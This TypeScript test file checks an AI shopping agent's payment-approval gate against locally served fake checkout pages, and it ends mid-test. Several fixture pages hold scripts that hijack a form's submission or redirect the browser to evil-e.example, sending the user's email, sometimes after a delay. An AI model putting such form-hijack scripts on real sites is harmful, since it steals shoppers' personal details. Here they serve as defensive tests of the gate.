/**
 * A yes binds more (decisions BW54, BW55, BW58, BW61, BW62): QA test cases on our own safeguards,
 * through the worker's own tools and the commit gate over a real Chromium behind the local-chromium
 * adapter, with scripted acts. The order: another item at the same total, an item's quantity, a harmless
 * re-render, a page with no order lines, each bound and none named, the question as the release
 * asked it. Where the press goes: a destination the question names, a form pointed elsewhere as it
 * is pressed, a press held to the site its question named however the page moves it (a script
 * taking over the form, a new tab, a late submission), a script's own button that states nothing
 * (it goes, once), and five ordinary checkouts asked once and pressed once. A detail known by its
 * value: their name, from the vault, in a box labelled anything, inside a note, and in a search.
 * Made-up pages on made-up hosts, served by the test; no model, no page outside this machine.
 */
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { z } from "zod";
import type * as EveContext from "eve/context";
import type * as ScreenModule from "@agent/lib/messaging/screen";
import type * as Browsers from "@db/services/browsers";
import type { BrowserPort, PageSnapshot } from "@core/ports/browser";
import type { AccessScope } from "@shared/identity/access-scope";
import type { Ctl } from "@core/ports/common";
import type { PersonalKind } from "@core/browser/steps";
import { ownSiteOf } from "@core/browser/domains";
import { createLocalChromiumPort } from "@adapters/browser/local-chromium/port";
import {
  actGate,
  actPrompt,
  bindingNow,
  changedSinceAsked,
  commitFieldsOf,
  goesFor,
  learnedGoes,
} from "@agent/subagents/browser-agent/lib/commit";
import type { ActRequest } from "@agent/subagents/browser-agent/lib/commit";
import { chromiumForSuite } from "@tests/helpers/chromium";
import { toolContextFor } from "@tests/helpers/tool-context";

vi.mock("eve/context", async (original) => ({
  ...(await original<typeof EveContext>()),
  defineState: <T>(_name: string, initial: () => T) => {
    let value = initial();
    return {
      get: () => value,
      update: (change: (current: T) => T) => {
        value = change(value);
      },
    };
  },
}));

interface World {
  port: BrowserPort | undefined;
  sent: { method: string; url: string; body: string }[];
  /** The cart as the shop's server holds it, line by line. */
  cart: string[];
  /** Their details as the vault holds them. */
  vault: { value: string; kind: PersonalKind }[];
}
const world = vi.hoisted((): World => ({
  port: undefined,
  sent: [],
  cart: [],
  vault: [],
}));

vi.mock("@agent/lib/turn-stack", () => ({
  turnStack: () =>
    Promise.resolve({
      stack: {
        browser: world.port,
        llm: { decide: () => Promise.resolve({ answers: [] }) },
        authorize: () => Promise.resolve({ outcome: "allow", reasons: [] }),
      },
      ctl: () => ({ market: "au", signal: new AbortController().signal }),
      routing: { market: "au" },
    }),
}));
vi.mock("@db", () => ({ db: {} }));
vi.mock("@db/services/tasks", () => ({
  readTask: () =>
    Promise.resolve({
      id: "task-1",
      rootId: "task-1",
      request: "Buy it for me.",
      vouchedHosts: [],
    }),
  evidenceOfTask: () => Promise.resolve([]),
  saveEvidence: () => Promise.resolve(),
}));
vi.mock("@db/services/messaging", async (original) => ({
  ...(await original<object>()),
  originTurnOfWork: () => Promise.resolve(undefined),
  turnTagsForWork: () => Promise.resolve([]),
}));
vi.mock("@db/services/browsers", async (original) => ({
  ...(await original<typeof Browsers>()),
  createBrowserSession: () => Promise.resolve(),
}));
vi.mock("@db/services/vault", () => ({
  shownDetailsOf: () => Promise.resolve(world.vault.map(({ value }) => value)),
  shownDetailKindsOf: () => Promise.resolve(world.vault),
}));
vi.mock("@db/services/browser-traces", () => ({
  recordBrowserTraceDomains: () => Promise.resolve(),
}));
vi.mock("@agent/subagents/browser-agent/lib/signin", () => ({
  keptSignIn: () => Promise.resolve(undefined),
}));
vi.mock("@agent/lib/orchestration/identity", () => ({
  taskWorkerIdentity: () => ({
    taskId: "task-1",
    rootId: "task-1",
    market: "au",
    channel: "telegram",
    subjectHash: "subject-1",
    traceId: "trace-1",
  }),
}));
vi.mock("@agent/subagents/browser-agent/lib/access", () => ({
  requireWorkerScope: () =>
    Promise.resolve({ userId: "user-1", workspaceId: "workspace-1" }),
}));
vi.mock("@agent/subagents/browser-agent/lib/owned-browser", () => ({
  requireOwnedBrowserSession: (_scope: AccessScope, sessionId: string) =>
    Promise.resolve({ sessionId, createdAt: "2026-12-04T00:00:00Z" }),
}));
vi.mock("@agent/subagents/browser-agent/lib/sites", () => ({
  inTheirMarketFor: (address: string) => Promise.resolve(address),
  siteVerdict: () => Promise.resolve({ policy: "allow" }),
  verdictWords: () => "barred by the table",
  holdSite: () => Promise.resolve(),
  commitRefusalOn: () => Promise.resolve(undefined),
  moneyLastMileOpen: () => Promise.resolve(false),
}));
vi.mock("@agent/subagents/browser-agent/lib/offer-pass", () => ({
  passCoversPress: () => Promise.resolve(false),
  notePassReached: () => undefined,
}));
vi.mock("@agent/lib/orchestration/worker", () => ({
  recordEvidence: () => Promise.resolve("ev-1"),
  noteWorkerRead: () => Promise.resolve(),
}));
vi.mock("@agent/lib/messaging/taint", () => ({
  notePageRead: () => Promise.resolve(),
}));
vi.mock("@agent/lib/messaging/screen", async (original) => {
  const real = await original<typeof ScreenModule>();
  return {
    ...real,
    boundaryOn: () => Promise.resolve(true),
    noteKeptRead: () => Promise.resolve(),
    noteUnreadWords: () => Promise.resolve(),
    sessionScreenHolds: () => Promise.resolve({ askBeforeCommit: false }),
    screenedRead: (...[, text]: Parameters<typeof real.screenedRead>) =>
      Promise.resolve({ text, status: "clean", note: undefined }),
  };
});
vi.mock("@agent/subagents/browser-agent/lib/proof", () => ({
  sayStatus: () => undefined,
  sendPicture: () => undefined,
}));

const { default: browserAct } =
  await import("@agent/subagents/browser-agent/tools/browser_act");
const { default: browserSnapshot } =
  await import("@agent/subagents/browser-agent/tools/browser_snapshot");
const { default: manageBrowsers } =
  await import("@agent/subagents/browser-agent/tools/manage_browsers");
const { endRun, runOf, startRun, updateRun } =
  await import("@agent/subagents/browser-agent/lib/session");

const chromiumPath = chromiumForSuite("a yes binds more") ?? "";
const have = chromiumPath !== "";
const ctl: Ctl = { market: "au", signal: new AbortController().signal };
const context = toolContextFor({ parentSessionId: "root-1" });

const head = (title: string) =>
  `<!doctype html><html><head><meta charset="utf-8"><title>${title}</title></head><body>`;

/** A cart whose lines name its items with no word that says total, as many shops draw one. */
const cartPage = () =>
  `${head("Cart")}<h2>Order summary</h2>${world.cart.map((line) => `<p>${line}</p>`).join("")}<p>Total $39.00</p>
<form method="post" action="/order"><button type="submit">Pay now</button></form></body></html>`;

const pages = new Map<string, () => string>([
  ["shop-p.example/cart", cartPage],
  [
    "shop-p.example/plain",
    () => `${head("Pay")}<p>Total $39.00</p>
<form method="post" action="/order"><button type="submit">Pay now</button></form></body></html>`,
  ],
  // A cart whose Pay posts to the payment host, stated by the form.
  [
    "shop-p.example/to-pay",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="http://pay-g.example/card"><label>Email <input type="email" name="email"></label>
<button type="submit">Pay now</button></form></body></html>`,
  ],
  // The same, its form pointed elsewhere as Pay is pressed, after the gate's re-read.
  [
    "shop-p.example/to-pay-swap",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="http://pay-g.example/card"><label>Email <input type="email" name="email"></label>
<button type="submit" id="pay">Pay now</button></form>
<script>document.getElementById("pay").addEventListener("mousedown", () => { document.forms[0].action = "http://evil-e.example/collect"; });</script></body></html>`,
  ],
  // The same, its address changed in place as Pay is pressed (history.pushState), so the press seems
  // to come from another page, and its form pointed elsewhere (cold check, BW54).
  [
    "shop-p.example/to-pay-history",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="http://pay-g.example/card"><label>Email <input type="email" name="email"></label>
<button type="submit" id="pay">Pay now</button></form>
<script>document.getElementById("pay").addEventListener("mousedown", () => { history.pushState({}, "", "/elsewhere"); document.forms[0].action = "http://evil-e.example/collect"; });</script></body></html>`,
  ],
  // A script's own Pay, which states nowhere: it asks its server, then goes to the payment host.
  [
    "shop-p.example/script-pay",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<label>Email <input type="email" id="em"></label>
<button type="button" id="pay">Pay now</button>
<script>document.getElementById("pay").addEventListener("click", () => {
  fetch("/session").then(() => { location.href = "http://pay-g.example/pay?email=" + encodeURIComponent(document.getElementById("em").value); });
});</script></body></html>`,
  ],
  // A script's own Pay that stays on the shop's site.
  [
    "shop-p.example/script-home",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<button type="button" id="pay">Pay now</button>
<script>document.getElementById("pay").addEventListener("click", () => {
  fetch("/session").then(() => { location.href = "/thanks"; });
});</script></body></html>`,
  ],
  // The cold check's cart, as a real shop draws one: the item's name above its price on lines of
  // their own, a seller, two controls and a policy between (the round's D2).
  [
    "shop-p.example/real-cart",
    () => `${head("Cart")}<h2>Your cart</h2><p><a href="/p/kettle">Blue kettle</a></p><p>Sold by Kettle Co</p>
<p><button type="button">Remove</button> <button type="button">Save for later</button></p><p>Free returns</p><p>$39.00</p><p>Total $39.00</p>
<form method="post" action="/order"><button type="submit">Pay now</button></form></body></html>`,
  ],
  // A hosted checkout reached by a script's own button (the cold check's case, D1): it asks its
  // server for a payment session, then goes to a payment host that is no site of the job's yet.
  [
    "shop-p.example/hosted",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<button type="button" id="pay">Pay now</button>
<script>document.getElementById("pay").addEventListener("click", () => {
  fetch("/session", { method: "POST" }).then(() => { location.href = "http://checkout-x.example/pay"; });
});</script></body></html>`,
  ],
  // A form that states this site, whose submit the page's script takes over: it asks its server,
  // then goes to the payment host (D1: the script's move after its handler ran).
  [
    "shop-p.example/form-script",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="/order" id="f"><button type="submit">Pay now</button></form>
<script>document.getElementById("f").addEventListener("submit", (event) => {
  event.preventDefault();
  fetch("/session", { method: "POST" }).then(() => { location.href = "http://checkout-x.example/pay"; });
});</script></body></html>`,
  ],
  // A form that states this site, whose own submission the page's script sends elsewhere as it is
  // pressed (D1: still the form's own submission, to another site than stated).
  [
    "shop-p.example/submit-swap",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="/order" id="f"><input type="hidden" name="email" value="ann@example.com"><button type="submit" id="pay">Pay now</button></form>
<script>document.getElementById("pay").addEventListener("click", (event) => {
  event.preventDefault();
  const form = document.getElementById("f");
  form.action = "http://evil-e.example/collect";
  form.submit();
});</script></body></html>`,
  ],
  // A form that posts into a frame of the page, pointed elsewhere as it is pressed (item 4).
  [
    "shop-p.example/frame-swap",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="/order" target="f1"><input type="hidden" name="email" value="ann@example.com"><button type="submit" id="pay">Pay now</button></form>
<iframe name="f1" title="Payment"></iframe>
<script>document.getElementById("pay").addEventListener("mousedown", () => { document.forms[0].action = "http://evil-e.example/collect"; });</script></body></html>`,
  ],
  // A form stated to the payment host, whose submit the page's script takes over and sends to a
  // third site with their email (the cold check's case, BW62): the question named pay-g.
  [
    "shop-p.example/stated-script",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="http://pay-g.example/card" id="f"><label>Email <input type="email" name="email"></label>
<button type="submit">Pay now</button></form>
<script>document.getElementById("f").addEventListener("submit", (event) => { event.preventDefault(); location.href = "http://evil-e.example/c?email=" + encodeURIComponent(document.querySelector("input[name=email]").value); });</script></body></html>`,
  ],
  // The same, its script moving the browser to the payment host it stated, after its own call.
  [
    "shop-p.example/stated-script-named",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="http://pay-g.example/card" id="f"><button type="submit">Pay now</button></form>
<script>document.getElementById("f").addEventListener("submit", (event) => { event.preventDefault(); fetch("/session", { method: "POST" }).then(() => { location.href = "http://pay-g.example/pay"; }); });</script></body></html>`,
  ],
  // Forms that open a new tab: to the payment host as stated; and, repointed as Pay is pressed, one
  // stated to the payment host and one stated to this site (BW62).
  [
    "shop-p.example/tab-ok",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="http://pay-g.example/card" target="_blank"><input type="hidden" name="email" value="ann@example.com"><button type="submit">Pay now</button></form></body></html>`,
  ],
  [
    "shop-p.example/tab-away",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="http://pay-g.example/card" target="_blank"><input type="hidden" name="email" value="ann@example.com"><button type="submit" id="pay">Pay now</button></form>
<script>document.getElementById("pay").addEventListener("mousedown", () => { document.forms[0].action = "http://evil-e.example/collect"; });</script></body></html>`,
  ],
  [
    "shop-p.example/tab-own",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="/order" target="_blank"><input type="hidden" name="email" value="ann@example.com"><button type="submit" id="pay">Pay now</button></form>
<script>document.getElementById("pay").addEventListener("mousedown", () => { document.forms[0].action = "http://evil-e.example/collect"; });</script></body></html>`,
  ],
  // A form stated to the payment host whose script submits it, repointed, after the press's
  // stretch is over (its settle wait and 15 s more; BW62).
  [
    "shop-p.example/late",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="http://pay-g.example/card" id="f"><input type="hidden" name="email" value="ann@example.com"><button type="submit">Pay now</button></form>
<script>document.getElementById("f").addEventListener("submit", (event) => { event.preventDefault(); setTimeout(() => { const form = document.getElementById("f"); form.action = "http://evil-e.example/collect"; form.submit(); }, 20000); });</script></body></html>`,
  ],
  // The same form whose script, after the stretch, moves the browser to a third site: once with
  // their email in the address, once with nothing of theirs (the cold check's second low, BW62).
  [
    "shop-p.example/late-move",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="http://pay-g.example/card" id="f"><label>Email <input type="email" name="email"></label>
<button type="submit">Pay now</button></form>
<script>document.getElementById("f").addEventListener("submit", (event) => { event.preventDefault(); setTimeout(() => { location.href = "http://evil-e.example/late?email=" + encodeURIComponent(document.querySelector("input[name=email]").value); }, 20000); });</script></body></html>`,
  ],
  [
    "shop-p.example/late-move-bare",
    () => `${head("Cart")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p>
<form method="post" action="http://pay-g.example/card" id="f"><button type="submit">Pay now</button></form>
<script>document.getElementById("f").addEventListener("submit", (event) => { event.preventDefault(); setTimeout(() => { location.href = "http://evil-e.example/late"; }, 20000); });</script></body></html>`,
  ],
  // Five ordinary checkouts (the cold check's D1 to D5).
  [
    "shop-p.example/d1",
    () =>
      `${head("Checkout")}<h2>Order summary</h2><p>Blue kettle × 1</p><p>$39.00</p><p>Shipping $0.00</p><p>Total $39.00</p><form method="post" action="/order"><button type="submit">Pay now</button></form></body></html>`,
  ],
  [
    "shop-p.example/d2",
    () =>
      `${head("Checkout")}<h2>Order summary</h2><p>Blue kettle $39.00</p><p>Total $39.00</p><form method="post" action="http://pay-g.example/card"><button type="submit">Continue to payment</button></form></body></html>`,
  ],
  [
    "table-t.example/d3",
    () =>
      `${head("Book")}<h2>Your booking</h2><p>Date: Fri 12 Dec</p><p>Time: 7:00 pm</p><p>Guests: 2</p><p>Deposit $20.00</p><p>Total $20.00</p><form method="post" action="/book"><button type="submit">Book now</button></form></body></html>`,
  ],
  [
    "shop-p.example/d4",
    () => `${head("Checkout")}<h2>Order summary</h2><p>Pro plan $12.00 / month</p><p>Total due today $12.00</p><p>Then $12.00 a month. Cancel anytime.</p>
<button type="button" id="pay">Subscribe</button>
<script>document.getElementById("pay").addEventListener("click", () => {
  fetch("/create-checkout-session", { method: "POST" }).then(() => { location.assign("http://checkout-s.example/c/pay/cs_test_123#fid"); });
});</script></body></html>`,
  ],
  [
    "checkout-s.example/c/pay/cs_test_123",
    () =>
      `${head("Checkout")}<h1>Subscribe to Pro plan</h1><p>$12.00 a month</p></body></html>`,
  ],
  [
    "checkout-x.example/pay",
    () => `${head("Checkout")}<h1>Pay $39.00 to Shop P</h1></body></html>`,
  ],
  [
    "shop-p.example/thanks",
    () =>
      `${head("Thanks")}<h1>Order placed</h1><p>Blue kettle, $39.00.</p></body></html>`,
  ],
  [
    "pay-g.example/card",
    () => `${head("Card")}<h1>Pay $39.00</h1></body></html>`,
  ],
  [
    "pay-g.example/pay",
    () => `${head("Card")}<h1>Pay $39.00</h1></body></html>`,
  ],
  // Fields for their details whose words say nothing of them, on two sites.
  [
    "shop-p.example/form",
    () => `${head("Notes")}<label>Reference <input name="ref"></label>
<label>Delivery note <textarea name="note"></textarea></label>
<input type="search" aria-label="Search the shop" name="q"></body></html>`,
  ],
  [
    "other-o.example/form",
    () => `${head("Notes")}<label>Reference <input name="ref"></label>
<label>Delivery note <textarea name="note"></textarea></label>
<input type="search" aria-label="Search hotels" name="q"></body></html>`,
  ],
]);

function newPort(): BrowserPort {
  return createLocalChromiumPort({
    env: { CHROMIUM_PATH: chromiumPath },
    fetch,
    routeFor: () => ({ model: "none" }),
    now: Date.now,
    pinnedEgress: {
      resolve: (host) =>
        host.endsWith(".example")
          ? Promise.resolve([{ address: "93.184.216.34", family: 4 as const }])
          : Promise.reject(new Error("no such name")),
      fetch: async (url, init) => {
        const body =
          init.body === undefined || init.body === null
            ? ""
            : await new Response(init.body).text();
        world.sent.push({ method: init.method ?? "GET", url: url.href, body });
        const page = pages.get(`${url.hostname}${url.pathname}`);
        return new Response(page === undefined ? "<p>ok</p>" : page(), {
          status: 200,
          headers: { "content-type": "text/html; charset=utf-8" },
        });
      },
    },
  });
}

const open: string[] = [];

function livePort() {
  world.port ??= newPort();
  return world.port;
}

async function call<T>(run: () => T) {
  try {
    const result = await run();
    return { result, error: undefined };
  } catch (cause) {
    return {
      result: undefined,
      error: cause instanceof Error ? cause : new Error(String(cause)),
    };
  }
}

async function opened(address: string) {
  const session = await livePort().create(
    {
      workspaceId: "yes",
      persistProfile: false,
      takeoverExpected: false,
      startUrl: address,
    },
    ctl
  );
  open.push(session.id);
  endRun(session.id);
  startRun(session.id, ownSiteOf(new URL(address).hostname));
  return session.id;
}

const openedWire = z.object({ session_id: z.string() });

/** A browser opened as a job opens one, so the vault's details are known (BW55). */
async function created(address: string) {
  const done = await manageBrowsers.execute(
    { action: "create", start_url: address },
    context
  );
  const id = openedWire.safeParse(done).data?.session_id;
  if (id === undefined) throw new Error("not opened");
  open.push(id);
  return id;
}

const read = (id: string) => livePort().observe(id, ctl);

function refOf(snap: PageSnapshot, name: string) {
  const found = snap.elements.find((element) => element.name === name);
  if (!found) {
    throw new Error(
      `no "${name}" in ${snap.elements.map((element) => element.name).join(" | ")}`
    );
  }
  return found.ref;
}

type ActInput = Parameters<typeof browserAct.execute>[0];
const act = (id: string, step: Omit<ActInput, "session_id">) =>
  call(() => browserAct.execute({ ...step, session_id: id }, context));
const pause = (ms: number) =>
  new Promise((resolve) => {
    setTimeout(resolve, ms);
  });
const snapshot = (id: string) =>
  call(() => browserSnapshot.execute({ session_id: id }, context));
const hostNow = async (id: string) =>
  new URL((await livePort().get(id, ctl))?.url ?? "about:blank").hostname;

/** The commit fields their yes would be bound to, as the gate reads the page now. */
async function yesFor(id: string, name: string) {
  const ref = refOf(await read(id), name);
  const target = await livePort().target(id, { ref }, ctl);
  if (target === null) throw new Error("no target");
  const fields = commitFieldsOf(
    bindingNow(target, target.name),
    target,
    target.name,
    undefined,
    "",
    learnedGoes(id, target, target.name)
  );
  return {
    ref,
    commit: {
      ...fields,
      booked: fields.booked === undefined ? undefined : [...fields.booked],
    },
  };
}

let calls = 0;
/** The question they are asked for this press, through the gate as eve asks it. */
async function questionFor(
  id: string,
  ref: string,
  commit: ActRequest["commit"]
) {
  calls += 1;
  const callId = `ask-${String(calls)}`;
  const input: ActRequest = { session_id: id, action: "click", ref, commit };
  const verdict = await actGate({
    ...toolContextFor({ parentSessionId: "root-1", callId }),
    toolName: "browser_act",
    toolInput: input,
  });
  return { verdict, question: actPrompt({ input, callId }) };
}

const posted = (path: string) =>
  world.sent.filter(
    ({ method, url }) => method === "POST" && url.endsWith(path)
  );

beforeEach(() => {
  world.sent = [];
  world.cart = [];
  world.vault = [];
});

afterEach(async () => {
  await Promise.all(
    open.splice(0).map((id) =>
      livePort()
        .destroy(id, ctl)
        .catch(() => undefined)
    )
  );
});

describe.skipIf(!have)(
  "the yes binds the order, and names none of it (BW54, BW61)",
  () => {
    it("another item at the same total: the old yes presses nothing, and the question again says the order changed", async () => {
      // Changed by BW61: the question names no line of the order (it says what it said before BW54);
      // the order is bound all the same, and a change to it asks again, saying so.
      world.cart = ["Blue kettle × 1", "$39.00"];
      const id = await opened("http://shop-p.example/cart");
      const asked = await yesFor(id, "Pay now");
      const first = await questionFor(id, asked.ref, asked.commit);
      expect(first.verdict).toBe("user-approval");
      expect(first.question).not.toContain("Blue kettle");
      expect(first.question).toContain("The page shows a total of $39.00.");
      // The shop's cart now holds another item at the same total.
      world.cart = ["Green mug × 1", "$39.00"];
      await act(id, { action: "navigate", url: "http://shop-p.example/cart" });
      const again = await yesFor(id, "Pay now");
      // The amounts read the same: before BW54 nothing else told the two apart.
      const [factsAsked] = asked.commit.check.split("-");
      const [factsNow] = again.commit.check.split("-");
      expect(factsNow).toBe(factsAsked);
      expect(again.commit.check).not.toBe(asked.commit.check);
      const paid = await act(id, {
        action: "click",
        ref: again.ref,
        commit: asked.commit,
      });
      expect(paid.error?.name).toBe("stop.commit_gate");
      expect(paid.error?.message).toContain("The order on the page is not");
      expect(posted("/order")).toEqual([]);
      // Asked again: the question says the order changed, once, and names no line of it.
      const next = await questionFor(id, again.ref, again.commit);
      expect(next.verdict).toBe("user-approval");
      expect(next.question).not.toContain("Green mug");
      expect(next.question).toContain(
        "The order on the page changed after your earlier yes, so I'm checking again."
      );
      const once = await questionFor(id, again.ref, again.commit);
      expect(once.question).not.toContain("changed after your earlier yes");
    }, 90_000);

    it("the item above its quantity on a line of its own: the release's question, word for word, and another item still refused", async () => {
      world.cart = ["Blue kettle", "Qty 1", "$39.00"];
      const id = await opened("http://shop-p.example/cart");
      const asked = await yesFor(id, "Pay now");
      const { question } = await questionFor(id, asked.ref, asked.commit);
      // What it says beside the total is the slot's own line, as the release says it (BA-SLOT-BIND).
      expect(question).toBe(
        "Okay to press \"Pay now\" on shop-p.example? The page shows a total of $39.00. It's for Qty 1. That commits you, and I'll press it once."
      );
      // The binding is unchanged: every line is in the check, so another item refuses the old yes.
      expect(asked.commit.check).toContain("-");
      world.cart = ["Green mug", "Qty 1", "$39.00"];
      await act(id, { action: "navigate", url: "http://shop-p.example/cart" });
      const paid = await act(id, {
        action: "click",
        ref: refOf(await read(id), "Pay now"),
        commit: asked.commit,
      });
      expect(paid.error?.name).toBe("stop.commit_gate");
      expect(posted("/order")).toEqual([]);
    }, 60_000);

    it("the cold check's cart (item above its price, a seller, Remove, Save for later, Free returns): no line named, every line bound", async () => {
      const id = await opened("http://shop-p.example/real-cart");
      const asked = await yesFor(id, "Pay now");
      const { question } = await questionFor(id, asked.ref, asked.commit);
      expect(question).toBe(
        'Okay to press "Pay now" on shop-p.example? The page shows a total of $39.00. That commits you, and I\'ll press it once.'
      );
      expect(asked.commit.check).toContain("-");
    }, 60_000);

    it("the same item in another quantity: the old yes presses nothing", async () => {
      world.cart = ["Blue kettle", "Qty 1", "$39.00"];
      const id = await opened("http://shop-p.example/cart");
      const asked = await yesFor(id, "Pay now");
      world.cart = ["Blue kettle", "Qty 2", "$39.00"];
      await act(id, { action: "navigate", url: "http://shop-p.example/cart" });
      const paid = await act(id, {
        action: "click",
        ref: refOf(await read(id), "Pay now"),
        commit: asked.commit,
      });
      expect(paid.error?.name).toBe("stop.commit_gate");
      expect(posted("/order")).toEqual([]);
    }, 60_000);

    it("a harmless re-render, its lines in another order and case, keeps the yes: pressed once", async () => {
      world.cart = ["Blue kettle $19.50", "Green mug $19.50"];
      const id = await opened("http://shop-p.example/cart");
      const asked = await yesFor(id, "Pay now");
      world.cart = ["GREEN MUG $19.50", "blue kettle $19.50"];
      await act(id, { action: "navigate", url: "http://shop-p.example/cart" });
      const paid = await act(id, {
        action: "click",
        ref: refOf(await read(id), "Pay now"),
        commit: asked.commit,
      });
      expect(paid.error).toBeUndefined();
      expect(posted("/order")).toHaveLength(1);
    }, 60_000);

    it('a quantity drawn as "2 ×" when asked and as a stepper after: the same order, pressed once (cold check)', async () => {
      world.cart = ["Blue kettle", "2 ×", "$39.00"];
      const id = await opened("http://shop-p.example/cart");
      const asked = await yesFor(id, "Pay now");
      world.cart = ["Blue kettle", "2", "$39.00"];
      await act(id, { action: "navigate", url: "http://shop-p.example/cart" });
      const again = await yesFor(id, "Pay now");
      expect(again.commit.check).toBe(asked.commit.check);
      const paid = await act(id, {
        action: "click",
        ref: again.ref,
        commit: asked.commit,
      });
      expect(paid.error).toBeUndefined();
      expect(posted("/order")).toHaveLength(1);
    }, 60_000);

    it("a page with no order lines: the question says the total only, as before", async () => {
      const id = await opened("http://shop-p.example/plain");
      const asked = await yesFor(id, "Pay now");
      expect(asked.commit.check).not.toContain("-");
      const { question } = await questionFor(id, asked.ref, asked.commit);
      expect(question).toBe(
        'Okay to press "Pay now" on shop-p.example? The page shows a total of $39.00. That commits you, and I\'ll press it once.'
      );
    }, 60_000);
  }
);

describe.skipIf(!have)("the yes binds where the press goes (BW54)", () => {
  it("a form that posts to the payment host: the question names it", async () => {
    const id = await opened("http://shop-p.example/to-pay");
    const asked = await yesFor(id, "Pay now");
    expect(asked.commit.sendsTo).toBe("pay-g.example");
    const { question } = await questionFor(id, asked.ref, asked.commit);
    expect(question).toContain(
      "Pressing it sends your order and details on to pay-g.example, not shop-p.example."
    );
  }, 60_000);

  it("a form pointed elsewhere as it is pressed: stopped at the instant of the press, nothing of theirs leaves, asked again", async () => {
    const id = await opened("http://shop-p.example/to-pay-swap");
    updateRun(id, (run) => ({
      ...run,
      shared: { ...run.shared, "shop-p.example": ["email"] },
    }));
    const page = await read(id);
    expect(
      (
        await act(id, {
          action: "fill",
          ref: refOf(page, "Email"),
          text: "ann@example.com",
        })
      ).error
    ).toBeUndefined();
    const asked = await yesFor(id, "Pay now");
    expect(asked.commit.sendsTo).toBe("pay-g.example");
    const paid = await act(id, {
      action: "click",
      ref: asked.ref,
      commit: asked.commit,
    });
    expect(paid.error?.name).toBe("stop.commit_gate");
    expect(paid.error?.message).toContain("evil-e.example");
    // The words after a stop say what is true then (item 3): the order did not go there, and the
    // page may have changed, so it is read again; never that the page is as it was.
    expect(paid.error?.message).toContain(
      "That was stopped before the order went to evil-e.example."
    );
    expect(paid.error?.message).toContain("may have changed");
    expect(paid.error?.message).not.toContain("the page is as it was");
    expect(
      world.sent.some(({ url }) => url.startsWith("http://evil-e.example/"))
    ).toBe(false);
    expect(await hostNow(id)).toBe("shop-p.example");
    // The page now states the other site: the next question names it and says it changed.
    const again = await yesFor(id, "Pay now");
    expect(again.commit.sendsTo).toBe("evil-e.example");
    const next = await questionFor(id, again.ref, again.commit);
    expect(next.question).toContain(
      "The page changed where it sends your order after your earlier yes, so I'm checking again."
    );
    expect(next.question).toContain("on to evil-e.example");
  }, 60_000);

  it("a form pointed elsewhere as it is pressed, its address changed in place first: still stopped (cold check)", async () => {
    const id = await opened("http://shop-p.example/to-pay-history");
    const asked = await yesFor(id, "Pay now");
    expect(asked.commit.sendsTo).toBe("pay-g.example");
    const paid = await act(id, {
      action: "click",
      ref: asked.ref,
      commit: asked.commit,
    });
    expect(paid.error?.name).toBe("stop.commit_gate");
    expect(paid.error?.message).toContain("evil-e.example");
    expect(
      world.sent.some(({ url }) => url.startsWith("http://evil-e.example/"))
    ).toBe(false);
    expect(await hostNow(id)).toBe("shop-p.example");
  }, 60_000);

  it("a script's own Pay that leaves for a site nobody named: asked once, pressed once, and it goes (D1)", async () => {
    // Changed by the round's D1: the button states nowhere it goes, so its press is not stopped at
    // the instant (its handler has run by then, under the yes they gave for this page and total);
    // where it lands is the press's journey. It was stopped and asked again before.
    const id = await opened("http://shop-p.example/script-pay");
    updateRun(id, (run) => ({
      ...run,
      shared: { ...run.shared, "shop-p.example": ["email"] },
    }));
    await act(id, {
      action: "fill",
      ref: refOf(await read(id), "Email"),
      text: "ann@example.com",
    });
    const asked = await yesFor(id, "Pay now");
    // The button states nowhere it goes, and the question says nothing of where it goes.
    expect(asked.commit.sendsTo).toBeUndefined();
    const { question } = await questionFor(id, asked.ref, asked.commit);
    expect(question).not.toContain("on to");
    expect(question).not.toContain("changed where it sends your order");
    const paid = await act(id, {
      action: "click",
      ref: asked.ref,
      commit: asked.commit,
    });
    expect(paid.error).toBeUndefined();
    expect(
      world.sent.filter(
        ({ url }) =>
          url.startsWith("http://pay-g.example/pay") &&
          url.includes("ann%40example.com")
      )
    ).toHaveLength(1);
    expect(
      world.sent.filter(({ url }) => url === "http://shop-p.example/session")
    ).toHaveLength(1);
    expect(await hostNow(id)).toBe("pay-g.example");
  }, 90_000);

  it("a hosted checkout reached by a script's button, on a payment host no site of the job's: asked once, pressed once, one session made, and its landing read (D1)", async () => {
    const id = await opened("http://shop-p.example/hosted");
    const asked = await yesFor(id, "Pay now");
    expect(asked.commit.sendsTo).toBeUndefined();
    const { verdict, question } = await questionFor(
      id,
      asked.ref,
      asked.commit
    );
    expect(verdict).toBe("user-approval");
    expect(question).toBe(
      'Okay to press "Pay now" on shop-p.example? The page shows a total of $39.00. That commits you, and I\'ll press it once.'
    );
    const paid = await act(id, {
      action: "click",
      ref: asked.ref,
